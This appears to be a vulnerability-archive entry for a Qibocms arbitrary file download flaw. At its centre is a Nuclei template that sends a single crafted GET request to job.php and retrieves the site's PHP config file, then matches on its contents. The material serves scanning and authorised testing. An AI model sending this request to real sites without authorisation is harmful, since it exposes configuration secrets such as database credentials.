---
title: 'qibocms-file-download: Qibocms - Arbitrary File Download'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Qibocms
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/qibocms-file-download.yaml
biupoc_url: https://poc.biu.life/ti/RRjwXXkChbtaikWL3XXrCA6P56F06T2VSBxjbCCS_fF3vwx75ZrexcxaI37SLwQPauwN5IxkcUqWqMgJ_PAHyS71h-nUdA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qibocms-file-download.yaml
- https://peiqi.wgpsec.org/wiki/cms/%E9%BD%90%E5%8D%9ACMS/%E9%BD%90%E5%8D%9ACMS%20V7%20job.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://qkl.seebug.org/vuldb/ssvid-89583
- https://zone.ci/aliyun/ali_nonvd/251439.html
- https://blog.csdn.net/m0_46371267/article/details/124346624
- https://www.ctfiot.com/101158.html
- https://www.ddpoc.com/DVB-2023-4129.html
- https://stack.chaitin.com/poc/detail/662
---

# qibocms-file-download: Qibocms - Arbitrary File Download

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RRjwXXkChbtaikWL3XXrCA6P56F06T2VSBxjbCCS_fF3vwx75ZrexcxaI37SLwQPauwN5IxkcUqWqMgJ_PAHyS71h-nUdA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Qibocms
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Qibocms is vulnerable to arbitrary file download vulnerability.

## PoC

```yaml
id: qibocms-file-download

info:
  name: Qibocms - Arbitrary File Download
  author: theabhinavgaur
  severity: high
  description: Qibocms is vulnerable to arbitrary file download vulnerability.
  classification:
    cwe-id: CWE-200,CWE-552
  metadata:
    verified: true
    max-request: 1
  tags: qibocms,lfr,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/do/job.php?job=download&url=ZGF0YS9jb25maWcucGg8"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<?php"
          - "$webdb"
        condition: and

      - type: word
        part: header
        words:
          - "filename=config"

      - type: status
        status:
          - 200
# digest: 4a0a004730450220263512b6b2e31b66e869bf4f47cec97eecaa7bdfcb52ac9a5920211ba2e8a50c0221008991476dd785576d7d2a1aa29223dfa683bda50fba6014a8606725ea1839f54e:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_qibocms-file-download-qibocms-arbitrary-file-download.yaml`](../../pocs/2025/2025_qibocms-file-download-qibocms-arbitrary-file-download.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/qibocms-file-download.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/qibocms-file-download.yaml
- https://peiqi.wgpsec.org/wiki/cms/%E9%BD%90%E5%8D%9ACMS/%E9%BD%90%E5%8D%9ACMS%20V7%20job.php%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.html
- https://qkl.seebug.org/vuldb/ssvid-89583
- https://zone.ci/aliyun/ali_nonvd/251439.html
- https://blog.csdn.net/m0_46371267/article/details/124346624
- https://www.ctfiot.com/101158.html
- https://www.ddpoc.com/DVB-2023-4129.html
- https://stack.chaitin.com/poc/detail/662
